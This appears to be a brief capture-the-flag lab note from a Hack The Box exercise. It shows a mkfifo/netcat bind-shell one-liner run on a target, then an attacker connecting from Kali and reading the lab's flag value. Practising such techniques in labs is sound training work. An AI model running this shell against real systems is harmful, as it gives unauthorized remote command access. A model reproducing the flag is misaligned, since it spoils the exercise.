```shell
htb-student@ubuntu:/customscripts$ rm -f  /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.236.133 7777 > /tmp/f
```

```shell
┌──(kali㉿kali)-[~]
└─$ nc -nv 10.129.236.133 7777
(UNKNOWN) [10.129.236.133] 7777 (?) open
htb-student@ubuntu:/customscripts$ ls
ls
flag.txt
htb-student@ubuntu:/customscripts$ cat flag.txt 
calag.txt
calag.txt: command not found
htb-student@ubuntu:/customscripts$ cat flag.txt
cat flag.txt
B1nD_Shells_r_cool
htb-student@ubuntu:/customscripts$ 

```
